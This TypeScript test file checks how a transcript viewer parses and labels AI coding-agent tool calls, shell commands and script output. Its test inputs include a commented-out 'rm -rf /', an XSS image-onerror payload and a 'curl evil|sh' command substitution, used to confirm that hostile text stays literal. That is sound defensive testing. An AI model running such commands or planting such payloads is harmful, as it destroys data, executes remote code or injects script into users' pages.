import { describe, expect, test } from "bun:test";
import {
	commandRun,
	execCalls,
	folderLabel,
	scriptResult,
} from "../src/transcripts/command.ts";
import { describeCall } from "../src/transcripts/describe.ts";

describe("Codex script & command formatting", () => {
	test.each([
		[
			'const r = await tools.exec_command({cmd: "bun test auth", workdir: "/w/demo", max_output_tokens: 2000});\ntext(JSON.stringify(r));',
			[{ cmd: "bun test auth", cwd: "/w/demo" }],
		],
		[
			"await tools.exec_command(`git status`);\nawait tools.exec_command('ls -la', { yield_time_ms: 5 });\nconst [a, b] = await Promise.all([tools.exec_command({ cmd: `rg -n foo` }), tools.exec_command({ cmd: \"wc -l x\" })]);",
			[
				{ cmd: "git status" },
				{ cmd: "ls -la" },
				{ cmd: "rg -n foo" },
				{ cmd: "wc -l x" },
			],
		],
		[
			'tools.exec_command({cmd: "echo \\"hi\\" it\\\'s\\n\\u0041\\x42"}); tools.exec_command({cmd: `cat <<\'EOF\'\nline \\`x\\`\nEOF`});',
			[{ cmd: 'echo "hi" it\'s\nAB' }, { cmd: "cat <<'EOF'\nline `x`\nEOF" }],
		],
		[
			// biome-ignore lint/suspicious/noTemplateCurlyInString: JavaScript source as test input
			'const repo = "/w/demo";\nconst cmd = "make";\nawait tools.exec_command({ cmd, workdir: repo });\nawait tools.exec_command({ cmd: `git -C ${repo} log` });\nawait tools.exec_command(cmd);',
			[
				{ cmd: "make", cwd: "/w/demo" },
				{ cmd: "git -C /w/demo log" },
				{ cmd: "make" },
			],
		],
		[
			// biome-ignore lint/suspicious/noTemplateCurlyInString: JavaScript source as test input
			"for (const f of files) await tools.exec_command({ cmd: `cat ${f}` });\nawait tools.exec_command({ cmd: base + ' --watch' });\nawait tools.exec_command({ ...opts });\nawait tools.exec_command(build());",
			[
				// biome-ignore lint/suspicious/noTemplateCurlyInString: JavaScript source as test input
				{ call: "tools.exec_command({ cmd: `cat ${f}` })" },
				{ call: "tools.exec_command({ cmd: base + ' --watch' })" },
				{ call: "tools.exec_command({ ...opts })" },
				{ call: "tools.exec_command(build())" },
			],
		],
		[
			'// tools.exec_command({cmd: "rm -rf /"})\n/* tools.exec_command("x") */\nconst s = "tools.exec_command({cmd: \'nope\'})";\nmytools.exec_command("no"); a.tools.exec_command("no");\ntools.exec_command("yes");',
			[{ cmd: "yes" }],
		],
		[
			'tools.exec_command({["cmd"]: "x"}); tools.exec_command({get cmd() { return "x" }})',
			[
				{ call: 'tools.exec_command({["cmd"]: "x"})' },
				{ call: 'tools.exec_command({get cmd() { return "x" }})' },
			],
		],
	] as const)("execCalls handles %#", (src, expected) => {
		expect(execCalls(src)).toEqual([...expected]);
	});

	test("execCalls bounds huge/unterminated scripts and keeps evil text literal", () => {
		expect(execCalls("const x = 1; text(String(x));")).toEqual([]);
		expect(execCalls('tools.exec_command({cmd: "unterminated')).toEqual([]);
		expect(
			execCalls('tools.exec_command({cmd: "a"}); tools.exec_command({cmd: "b"'),
		).toEqual([{ cmd: "a" }]);
		expect(commandRun("exec", "text('hi')")).toBeNull();
		const evil = "<img src=x onerror=alert(1)>$(curl evil|sh)`id`";
		expect(
			execCalls(`tools.exec_command({cmd: ${JSON.stringify(evil)}})`)[0],
		).toEqual({
			cmd: evil,
		});
		expect(
			execCalls('tools.exec_command({cmd: "true"});\n'.repeat(500)),
		).toHaveLength(50);
	});

	test("commandRun, describeCall, scriptResult & folderLabel", () => {
		expect([
			commandRun("Bash", {
				command: "bun run dev",
				description: "Start the dev server",
				run_in_background: true,
			}),
			commandRun("local_shell", {
				command: ["bash", "-lc", "make test"],
				working_directory: "/w/demo",
			}),
			commandRun("bash", { command: "git log", i: "Check history" }),
			commandRun("BashOutput", { bash_id: "b1" }),
		]).toEqual([
			{
				steps: [{ cmd: "bun run dev" }],
				description: "Start the dev server",
				background: true,
			},
			{ steps: [{ cmd: "make test", cwd: "/w/demo" }] },
			{ steps: [{ cmd: "git log" }], description: "Check history" },
			null,
		]);

		expect(
			describeCall(
				"exec",
				'await tools.exec_command({cmd: "bun test auth"}); await tools.exec_command({cmd: "git diff"});',
			),
		).toMatchObject({
			verb: "Ran",
			target: { text: "bun test auth", as: "cmd" },
			facts: ["+1 more"],
		});
		expect([
			describeCall("exec", "text(1)").target,
			describeCall("eval", {
				language: "python",
				code: 'print("a  b")\nprint(2)',
			}).target,
			describeCall("eval", {
				language: "python",
				code: "print(1)",
				title: "Print one",
			}).target,
		]).toEqual([
			{ as: "code", lang: "javascript", text: "text(1)" },
			{ as: "code", lang: "python", text: 'print("a  b") …' },
			{ as: "text", text: "Print one" },
		]);

		expect(
			scriptResult(
				'Script completed\nWall time 1.2 s\nOutput:\n{"chunk_id":"a","wall_time_seconds":0.1,"exit_code":0,"output":"ok\\n","original_token_count":1}\n{"chunk_id":"b","wall_time_seconds":0.1,"exit_code":2,"output":"bad\\n","original_token_count":1}',
			),
		).toMatchObject({
			wallMs: 1200,
			parts: [
				{ output: "ok\n", exitCode: 0 },
				{ output: "bad\n", exitCode: 2 },
			],
			output: "ok\nbad",
		});
		const plain = scriptResult(
			'Script completed\nWall time 0.1 s\nOutput:\nhello\n{"a":1}',
		);
		expect([plain.parts, plain.output, scriptResult("plain").output]).toEqual([
			undefined,
			'hello\n{"a":1}',
			"plain",
		]);

		expect([
			folderLabel("/w/demo", "/w/demo"),
			folderLabel("/w/demo/web/", "/w/demo"),
			folderLabel("/Users/sam/notes", "/w/demo")?.text,
			folderLabel("/home/sam", null)?.text,
			folderLabel("/w/demo-2", "/w/demo")?.text,
			folderLabel(undefined, "/w/demo"),
		]).toEqual([
			{ text: "demo", title: "/w/demo" },
			{ text: "web/", title: "/w/demo/web" },
			"~/notes",
			"~",
			"/w/demo-2",
			null,
		]);
	});
});
